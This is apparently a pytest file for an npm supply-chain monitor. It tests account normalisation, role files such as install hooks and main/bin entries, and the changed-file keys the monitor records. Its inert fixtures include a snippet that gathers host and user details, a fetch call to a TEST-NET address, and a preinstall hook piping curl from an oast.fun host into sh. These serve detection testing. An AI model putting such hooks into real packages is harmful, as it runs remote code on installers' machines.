"""npm's link keys (`ecosystems/npm/links.py`, step 4 W23): account normalisation, new-like
packages, role files and their keys. Inert fixtures only (`example.invalid`, TEST-NET)."""

import json
from collections.abc import Mapping
from datetime import UTC, datetime, timedelta

import pytest

from kitsunox.core.models import Change, PackageVersionRef, PublishInfo, VersionSnapshot
from kitsunox.ecosystems.npm.links import (
    FileKeySink,
    account_keys,
    file_keys,
    hooks_hash,
    new_like,
    normalise_email,
    release_keys,
    role_base,
    role_files,
)
from kitsunox.util.sketch import sketch

T0 = datetime(2026, 12, 1, 12, 0, tzinfo=UTC)
BODY = b"""
const os = require('os');
function collect(target) {
  const info = { host: os.hostname(), user: os.userInfo().username, dir: process.cwd() };
  for (let i = 0; i < 3; i++) { info['k' + i] = target[i]; }
  return JSON.stringify(info);
}
module.exports = collect;
"""


def snap(
    manifest: Mapping[str, object] | None = None,
    *,
    publisher: str | None = "someone",
    trusted: str | None = None,
    name: str = "pkg-a",
    version: str = "1.0.0",
    at: datetime = T0,
) -> VersionSnapshot:
    return VersionSnapshot(
        ref=PackageVersionRef(ecosystem="npm", name=name, version=version),
        publish=PublishInfo(published_at=at, publisher=publisher, trusted_publisher=trusted),
        manifest=dict(manifest or {}),
    )


@pytest.mark.parametrize(
    ("raw", "key"),
    [
        ("  Some.One+npm@GoogleMail.com ", "someone@gmail.com"),
        ("dev+tag@example.invalid", "dev@example.invalid"),
        ("Dev.Name@Example.Invalid", "dev.name@example.invalid"),
        ("noreply@example.invalid", None),
        ("someone@users.no-reply.example.invalid", None),
        ("npm-oidc-no-reply@github.com", None),
        ("support@npmjs.com", None),
        ("not an address", None),
        ("@example.invalid", None),
        ("a@localhost", None),
        (None, None),
        (42, None),
    ],
)
def test_email_normalisation(raw: object, key: str | None) -> None:
    assert normalise_email(raw) == key


def test_account_keys_publisher_and_emails() -> None:
    manifest = {
        "_npmUser": {"name": "SomeOne", "email": "S.O+x@gmail.com"},
        "maintainers": [
            {"name": "SomeOne", "email": "s.o@gmail.com"},
            {"name": "other", "email": "other@example.invalid"},
            {"name": "npm", "email": "support@example.invalid"},
            "junk",
        ],
    }
    assert account_keys(snap(manifest, publisher="SomeOne")) == (
        ("email", "other@example.invalid"),
        ("email", "so@gmail.com"),
        ("publisher", "someone"),
    )


def test_trusted_publishing_skips_the_publisher() -> None:
    manifest = {
        "_npmUser": {"name": "GitHub Actions", "email": "npm-oidc-no-reply@github.com"},
        "maintainers": [{"name": "owner", "email": "owner@example.invalid"}],
    }
    keys = account_keys(snap(manifest, publisher="GitHub Actions", trusted="github"))
    assert keys == (("email", "owner@example.invalid"),)


def test_new_like() -> None:
    first = Change(new=snap())
    assert new_like(first, None)
    update = Change(new=snap(version="1.0.1"), previous=snap())
    assert not new_like(update, None)
    assert new_like(update, T0 - timedelta(days=10))
    assert not new_like(update, T0 - timedelta(days=400))


def test_release_keys_needs_a_publish_time() -> None:
    change = Change(new=snap(at=T0).model_copy(update={"publish": PublishInfo()}))
    assert release_keys(change, seen_at=T0, run_id="r", first_release=None) is None
    found = release_keys(Change(new=snap()), seen_at=T0, run_id="r", first_release=None)
    assert found is not None and found.new_like and found.accounts == (("publisher", "someone"),)


def test_role_files() -> None:
    files = {
        "package.json": json.dumps(
            {
                "main": "lib/index.js",
                "bin": {"tool": "./bin/cli.js", "gone": "bin/missing.js"},
                "scripts": {"postinstall": "node setup.js"},
            }
        ).encode(),
        "lib/index.js": BODY,
        "bin/cli.js": BODY,
        "setup.js": BODY,
        "other.js": BODY,
    }
    assert role_files(files) == {
        "setup.js": "install",
        "lib/index.js": "main",
        "bin/cli.js": "bin",
    }


def test_file_keys_new_or_changed_role_files_only() -> None:
    manifest = {"main": "index.js", "scripts": {"postinstall": "node setup.js"}}
    base = {"package.json": json.dumps(manifest).encode(), "index.js": BODY, "setup.js": BODY}
    changed = BODY + b"\nfetch('http://192.0.2.10/c');\n"
    new = {**base, "setup.js": changed}
    found = file_keys(snap(manifest), new, hooks_hash(base))
    assert [(f.path, f.role) for f in found] == [("setup.js", "install")]
    assert found[0].sketch is not None
    # A new package: every role file.
    assert [f.path for f in file_keys(snap(manifest), new, None)] == ["index.js", "setup.js"]


def test_short_files_keep_only_their_endpoints_and_hook_lines_count() -> None:
    manifest = {"scripts": {"preinstall": "curl https://abcd1234.oast.fun/x | sh"}}
    files = {"package.json": json.dumps(manifest).encode(), "index.js": b"module.exports=1"}
    found = file_keys(snap(manifest), files, None)
    assert [(f.path, f.sketch, f.endpoints) for f in found] == [
        ("package.json#hooks", None, (("oast", "abcd1234.oast.fun"),))
    ]
    # Unchanged hook lines are not recorded again.
    assert file_keys(snap(manifest), files, hooks_hash(files)) == []


def test_sink_collects_in_order() -> None:
    sink = FileKeySink()
    files = {"package.json": b'{"main": "index.js"}', "index.js": BODY}
    sink(snap(name="pkg-b"), files, None)
    sink(snap(name="pkg-a"), files, sink.base(snap(name="pkg-a"), {}))
    sink(snap(name="pkg-c"), files, sink.base(snap(name="pkg-c"), files))  # unchanged: nothing
    assert [f.package for f in sink.taken()] == ["pkg-a", "pkg-b"]
    assert sink.taken() == []


def test_registry_placeholders_are_not_recorded() -> None:
    stage = snap({"stub": True}, version="0.0.0-stage")
    assert release_keys(Change(new=stage), seen_at=T0, run_id="r", first_release=None) is None


def test_a_changed_role_file_carries_its_previous_version() -> None:
    """Fix loop F8 (U9-4): the base's keys of a changed file's path ride with it
    (`PriorKeys`, with the base's publish time), so the link store knows what the package
    had before a seed copied it. A new path, a base without a publish time, carry none."""
    manifest = {"main": "index.js", "bin": "cli.js"}
    base = {"package.json": json.dumps(manifest).encode(), "index.js": BODY}
    new = {**base, "index.js": BODY + b"\n// v2\n", "cli.js": BODY}
    sink = FileKeySink()
    sink(snap(manifest, version="1.1.0"), new, sink.base(snap(at=T0 - timedelta(days=400)), base))
    by_path = {f.path: f for f in sink.taken()}
    before = by_path["index.js"].prior
    assert before is not None and before.published_at == T0 - timedelta(days=400)
    assert before.sketch is not None and before.sketch.sha256 == sketch(BODY).sha256
    assert by_path["cli.js"].prior is None
    undated = snap().model_copy(update={"publish": PublishInfo(published_at=None)})
    assert role_base(undated, base).prior == {}
    assert [f.prior for f in file_keys(snap(manifest), new, role_base(undated, base))] == [
        None,
        None,
    ]
